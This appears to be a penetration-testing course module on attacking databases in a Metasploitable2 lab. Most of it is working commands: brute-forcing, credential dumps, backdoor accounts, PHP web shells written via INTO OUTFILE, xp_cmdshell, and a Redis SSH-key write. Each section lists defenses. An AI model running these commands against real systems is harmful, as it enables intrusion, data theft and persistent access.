# 05 — Database Attacks

Databases store the crown jewels — credentials, PII, financial records. This module covers direct database attacks beyond web-layer SQLi: direct connection attacks, privilege escalation inside databases, and credential extraction.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | Database protocols: MySQL (3306), MSSQL (1433), PostgreSQL (5432), Oracle (1521), Redis (6379), MongoDB (27017) |
| **L6 Presentation** | TLS on database connections; data encoding |
| **L5 Session** | DB session hijacking, persistent connections |
| **L4 Transport** | TCP port attacks, connection exhaustion |
| **L3 Network** | IP-level DB access controls |
| **L2 Data Link** | LAN access to database segment |
| **L1 Physical** | Physical server access for cold forensics |

---

## Logical Order

```
1. Discover database services (from scanning phase)
2. Identify DBMS type and version
3. Test default/empty credentials
4. Brute-force credentials if needed
5. Enumerate: databases, tables, users, privileges
6. Extract sensitive data
7. Attempt privilege escalation (e.g. xp_cmdshell in MSSQL)
8. Test for in-band SQLi (from web apps, module 04)
9. Document all findings
```

---

## Tools

### SQLMap — Database Exploitation (Deep Dive)

```bash
# Direct database connection (not via web app)
sqlmap -d "mysql://root:@192.168.56.102:3306/mysql" --dbs --batch

# PostgreSQL
sqlmap -d "pgsql://postgres:postgres@192.168.56.102:5432/postgres" --dbs --batch

# MSSQL with Windows auth
sqlmap -d "mssql://sa:password@192.168.56.102:1433/master" --dbs --batch

# Enumerate tables in target DB
sqlmap -d "mysql://root:@192.168.56.102:3306/dvwa" --tables --batch

# Dump all tables
sqlmap -d "mysql://root:@192.168.56.102:3306/dvwa" --dump-all --batch

# Execute OS commands (requires FILE privilege or xp_cmdshell)
sqlmap -d "mysql://root:@192.168.56.102:3306/" --os-cmd="id" --batch
sqlmap -d "mysql://root:@192.168.56.102:3306/" --os-shell --batch

# Upload a file/web shell
sqlmap -d "mysql://root:@192.168.56.102:3306/" \
  --file-write=/tmp/shell.php --file-dest=/var/www/html/shell.php --batch
```

**OSI Layer:** L7  
**Weakness exposed:** Unauthenticated/default access, full data dump, RCE  
**Defense:** Firewall DB ports; strong unique passwords; least privilege; no root for apps

---

### MySQL Client — Direct Attack

```bash
# Connect (unauthenticated — Metasploitable has empty root password)
mysql -h 192.168.56.102 -u root

# Inside MySQL shell:
SHOW DATABASES;
USE mysql;
SELECT user, host, authentication_string FROM user;
USE dvwa;
SHOW TABLES;
SELECT * FROM users;

# Create backdoor user
CREATE USER 'backdoor'@'%' IDENTIFIED BY 'P@ss123';
GRANT ALL PRIVILEGES ON *.* TO 'backdoor'@'%' WITH GRANT OPTION;
FLUSH PRIVILEGES;

# Read a file from the OS
SELECT LOAD_FILE('/etc/passwd');

# Write a web shell
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/cmd.php';
```

**OSI Layer:** L7 (MySQL protocol over TCP 3306)  
**Weakness exposed:** Empty passwords, LOAD_FILE/INTO OUTFILE → file read/write, RCE  
**Defense:** `bind-address = 127.0.0.1`; remove FILE privilege; require auth

---

### Hydra — Database Credential Brute-Force

```bash
# MySQL brute-force
hydra -l root -P /usr/share/wordlists/rockyou.txt 192.168.56.102 mysql

# MSSQL
hydra -l sa -P /usr/share/wordlists/rockyou.txt 192.168.56.102 mssql

# PostgreSQL
hydra -l postgres -P /usr/share/wordlists/rockyou.txt 192.168.56.102 postgres

# Multiple usernames
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/wordlists/rockyou.txt 192.168.56.102 mysql

# Rate limiting (threads)
hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 192.168.56.102 mysql
```

**OSI Layer:** L7, L4  
**Weakness exposed:** Weak/default database passwords  
**Defense:** Strong passwords; account lockout; fail2ban for DB ports; allow only app-server IPs

---

### Metasploit — Database Auxiliary Modules

```bash
msfconsole

# MySQL login scan
use auxiliary/scanner/mysql/mysql_login
set RHOSTS 192.168.56.102
set USERNAME root
set PASS_FILE /usr/share/wordlists/rockyou.txt
run

# MySQL version scan
use auxiliary/scanner/mysql/mysql_version
set RHOSTS 192.168.56.102/24
run

# MySQL hashdump (requires creds)
use auxiliary/scanner/mysql/mysql_hashdump
set RHOSTS 192.168.56.102
set USERNAME root
set PASSWORD ""
run

# MSSQL ping (discover MSSQL instances)
use auxiliary/scanner/mssql/mssql_ping
set RHOSTS 192.168.56.102/24
run

# MSSQL login
use auxiliary/scanner/mssql/mssql_login
set RHOSTS 192.168.56.102
set USERNAME sa
set PASS_FILE /usr/share/wordlists/rockyou.txt
run

# MSSQL xp_cmdshell
use auxiliary/admin/mssql/mssql_exec
set RHOSTS 192.168.56.102
set USERNAME sa
set PASSWORD password
set CMD "whoami"
run

# PostgreSQL login
use auxiliary/scanner/postgres/postgres_login
set RHOSTS 192.168.56.102
run
```

**OSI Layer:** L7, L4  
**Weakness exposed:** Default/weak creds, remote DB access, OS command exec  
**Defense:** Isolate DB on internal VLAN; block DB ports at perimeter

---

### MongoDB Exploitation (No-Auth)

```bash
# Connect — older versions have no auth by default
mongo 192.168.56.102:27017

# Inside mongo shell:
show dbs
use admin
db.getUsers()
db.system.users.find().pretty()
show collections
db.users.find().pretty()
db.users.findOne({username: "admin"})

# Dump all data
mongodump --host 192.168.56.102 --out /tmp/mongodump/

# Inject via app (NoSQL injection)
# username[$ne]=fake&password[$ne]=fake
```

**OSI Layer:** L7 (MongoDB binary protocol over TCP 27017)  
**Weakness exposed:** Unauthenticated access, full data dump  
**Defense:** Enable auth in mongod.conf (`security.authorization: enabled`); firewall port

---

### Redis Exploitation (No-Auth)

```bash
# Connect
redis-cli -h 192.168.56.102

# Commands
PING
INFO server
CONFIG GET *
KEYS *
GET keyname

# Write SSH key to authorized_keys (if redis runs as root)
redis-cli -h 192.168.56.102 CONFIG SET dir /root/.ssh
redis-cli -h 192.168.56.102 CONFIG SET dbfilename authorized_keys
redis-cli -h 192.168.56.102 SET payload "$(cat ~/.ssh/id_rsa.pub)\n"
redis-cli -h 192.168.56.102 BGSAVE
# Then: ssh root@192.168.56.102
```

**OSI Layer:** L7 (Redis protocol over TCP 6379)  
**Weakness exposed:** Unauthenticated RCE via config write, full data access  
**Defense:** Requirepass in redis.conf; bind to 127.0.0.1; run as non-root user

---

## Hands-On Lab Scenario

**Target:** Metasploitable2 / DVWA at 192.168.56.102

```bash
# Step 1 — Discover DB services
sudo nmap -sV -p 3306,5432,1433,27017,6379 192.168.56.102

# Step 2 — MySQL empty root password
mysql -h 192.168.56.102 -u root -e "SHOW DATABASES;"

# Step 3 — Dump DVWA user table
mysql -h 192.168.56.102 -u root -e "SELECT * FROM dvwa.users;"

# Step 4 — MySQL hashdump via Metasploit
msfconsole -q -x "use auxiliary/scanner/mysql/mysql_hashdump; \
  set RHOSTS 192.168.56.102; set USERNAME root; set PASSWORD ''; run; exit"

# Step 5 — Crack the hashes (see module 06)
# john --format=raw-md5 /tmp/hashes.txt

# Step 6 — Write shell via MySQL INTO OUTFILE
mysql -h 192.168.56.102 -u root -e \
  "SELECT '<?php system(\$_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/sx.php';"
curl "http://192.168.56.102/sx.php?c=id"
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| Empty/default DB passwords | Immediate full access | Enforce strong passwords at install |
| DB port exposed to internet | Direct attack surface | Firewall to app-server only; never expose externally |
| FILE privilege enabled (MySQL) | File read/write → RCE | Revoke FILE privilege; disable `secure_file_priv` bypass |
| xp_cmdshell enabled (MSSQL) | OS command execution | Disable xp_cmdshell; SQL Server surface area config |
| No auth on MongoDB/Redis | Full data exposure/RCE | Enable auth; bind to localhost; run as low-privilege user |
| Storing passwords as MD5 | Instant crack via rainbow tables | bcrypt / Argon2 with salting |
| No DB activity logging | Attacks go undetected | Enable general/audit log; SIEM alerts on anomalies |
